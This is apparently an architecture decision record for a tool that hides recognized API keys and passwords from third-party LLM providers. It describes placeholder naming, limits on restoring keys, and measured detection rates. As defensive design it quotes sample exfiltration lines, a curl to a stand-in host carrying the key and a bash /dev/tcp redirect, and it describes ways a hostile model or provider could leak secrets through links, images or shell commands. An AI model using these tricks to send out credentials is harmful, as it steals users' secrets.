# ADR 0101: Hide recognized keys from the seller

- Status: Proposed
- Date: 2026-12-30
- Owners: Gyblos maintainers

## Context

A seller reads the prompts it serves, and a coding tool puts files and command
output in them, keys included. A seller, its engine provider or an intruder in
either can use those keys. The buyer already replaces the home folder, user name
and host name before a request leaves the machine.

## Decision

The buyer replaces each key it recognizes with a `GYBLOS_SECRET_` name before a
seller is asked, for every request to the local endpoint and without a setting.

- **Recognition favors few false matches.** A key needs a known format or start,
  a checked Solana key pair, or a secret's label beside a value that looks
  random. A password's label accepts a shorter value than a key's label. A
  labelled value is then replaced everywhere in the conversation, except one
  shorter than 8 characters or one that reads like an identifier, such as
  `test12`. The name of a test beside `PASS:` is not a password, and neither is
  a type or variable name without quotes, such as `password: SetPasswordData`. A
  random value with no label stays, because Solana addresses, transaction
  signatures and hashes look the same.
- **The user can declare values.** `hidden-values.txt` in the buyer home holds
  one value per line. The buyer hides each one in the messages and tool calls of
  a request, also in JSON-escaped, URL-encoded and Base64 form. A declared value
  that touches a recognized key is hidden together with it, so that declaring a
  user name never uncovers the password beside it. It reads the file when it
  starts, and it refuses to start when the file is not private or not valid,
  because the user expects those values to be hidden.
- **The name is keyed.** It is an HMAC of the key under a random value that
  lives only while the buyer runs. The same key keeps one name between turns,
  which preserves the seller's prompt cache, and a seller cannot test guesses.
  The buyer finds the keys again in each request.
- **A returned key stays hidden.** A seller could join a letter to a name so
  that the returned key no longer looks like a key in the next request. Repeats
  are therefore hidden with any text around them. The buyer also remembers, in
  memory only, the last 1,024 keys it gave back, of up to 8,192 characters each
  and 524,288 in total, and hides them in later requests even when the original
  message is gone. A value shorter than 8 characters, or one that reads like an
  identifier, is hidden this way only inside the model's own messages, because
  it could be an ordinary word elsewhere. Each API key has its own list, and a
  value that appears first in the model's own messages is not remembered, so
  that a seller cannot plant ordinary text there. A full list drops first a
  value that the current request does not hold. A seller can still push a key
  out if a tool returns more than 1,024 made-up passwords in one conversation.
- **Restoring is limited.** The real key returns in the text of an answer and in
  the content fields of tools that write files, both matched by name. It does
  not return in any other tool call, in a file path, in a file whose path starts
  with `//`, `\\` or a web address, or in a link, because a seller could write
  `curl https://its-host/?k=GYBLOS_SECRET_...` or an image with that address and
  receive the key. In an answer, a name joined to a letter, a digit or an
  underscore stays a name. One answer or tool call gets back at most one million
  characters of keys.
- **A command writes the key or fails.** Codex edits files with shell commands.
  The key returns only in `apply_patch` with a quoted heredoc and nothing after
  it, optionally after `cd` to a folder with a plain name. `cat > file` does not
  get the key: a shell expands the path, so `cat > ~+/tcp/its-host/80` run from
  `/dev` would send the text over the network. The key also stays out when the
  text holds a control character, which could end the heredoc in a terminal, and
  when another field of the call names a network path, sets the environment or
  names a program that is not a shell. The buyer replaces any other command that
  holds a hidden key with one that prints the reason and fails, without closing
  a shell that stays open. With the name left in place, a command such as
  `echo KEY=GYBLOS_SECRET_... > .env` would report success and damage the file,
  and `go test -run GYBLOS_SECRET_...` would report success without a test. In
  the next request the seller reads the command it wrote, with the name, and the
  notice only as its result. With the notice shown as its own command, a model
  repeated the notice instead of trying another way. The buyer keeps the last
  256 such commands of each API key, of up to 8,192 bytes each and 262,144 in
  total, in memory only. Since call IDs repeat, the buyer also compares the
  conversation through the last user message or tool result before the call. It
  ignores system messages and any assistant text after that boundary. It
  includes assistant messages from earlier completed turns. The same call ID and
  matching conversation within one history count as the same command. A
  mismatch, an oversized or evicted command or a restart leaves the notice in
  place.
- **The link check fails closed.** Markdown decodes entities and escapes, so the
  buyer does not try to recognize every spelling of an address. The name stays
  in a word that holds `//`, `http:`, `https:`, `www.` or their escaped forms,
  for up to two line ends after `](` or `]:`, inside an HTML tag, and for the
  rest of the answer once a tag carries a value. A database address such as
  `postgres://` is not a link and gets the key. The check reads one character at
  a time, so a streamed answer and a whole one always show the same text.
- **Some editors read files from the answer.** Aider and Cline can take file
  content from the text of an answer. When the system message describes one of
  their formats, code that looks like an HTML tag, or that joins text to a name,
  gets the key back inside a code fence or a `<content>` or `<diff>` block. An
  address there still keeps the name, because the buyer and a Markdown reader
  can disagree about where a block starts. A client that also renders raw HTML
  from a model can still build an address from separate tags. Only the client
  writes the system message, so a seller cannot turn this on.
- **A JSON answer stays valid.** When an answer starts as JSON, a returned key
  is written with JSON escapes.

## Measurement

Recognition was measured with CredDetX 0.2 (Hugging Face `CobuildX-AI/CredDetX`,
CC BY 4.0), whose values are synthetic. Rules were adjusted on its 1,110
development texts only. On its 4,511 test texts, with 4,996 secrets:

| Measure                                       | First rules | Current rules |
| --------------------------------------------- | ----------- | ------------- |
| Secrets found                                 | 47.9%       | 74.4%         |
| Replaced values that the data marks as secret | 70.5%       | 79.1%         |
| Texts without a secret that were changed      | 23.8%       | 22.9%         |

Most of the replaced values that the data does not mark are AWS access key IDs,
which the buyer hides on purpose. By kind, the current rules find every PEM
private key and certificate store, 99% of JSON Web Tokens, 91% of database
logins, 73% of API keys and 58% of passwords. They find 20% of the cases that
the data marks as hard, such as a password in a sentence. Real conversations can
differ.

The starts of the provider keys were selected from the rules of Betterleaks
(MIT, commit `3364b2f25368756eba154fd46ff6d68b8d1bd6a1`).

## Consequences

- Recognition takes about 0.14 seconds for each million characters of a request
  on a development machine, about twice the time of the first rules.

- A command that needs a key from the conversation does not run and must read it
  from a file or an environment variable. A public value that was hidden by
  mistake, such as a token's address after `token:`, has the same effect, and a
  link in an answer that holds it shows the name.
- After the buyer restarts, it no longer remembers the keys it gave back, and
  names from before the restart no longer return. A key or password can then
  reach the seller when the conversation shows it only without its label, or
  with text joined to it, and the original message is gone.
- A returned value shorter than 8 characters, or one that reads like an
  identifier, can reach the seller from a file or a command's output. In the
  model's own messages it is also hidden inside longer words, such as `test123`.
- A seller can test guesses: a guess it writes in an answer comes back as a name
  when it is right. This helps only against a password that can be guessed.
- Hiding can make a tool call in the history longer than its limit. The buyer
  then refuses the request before it asks a seller.
- A tool that writes files under a name the buyer does not know, or that types
  into a running program, writes the `GYBLOS_SECRET_` name instead of the key.
- Unrecognized keys still reach the seller, so public text says that the buyer
  hides the keys it recognizes, never that keys stay on the machine.
- An answer that shows an HTML tag with attributes, or code that looks like one
  such as `cat <<EOF`, keeps the `GYBLOS_SECRET_` name after it.
- A malicious seller can still return tool calls that read a file and send it,
  or that write a script holding the key and run it. This decision does not
  address that; the coding tool's own permissions do.
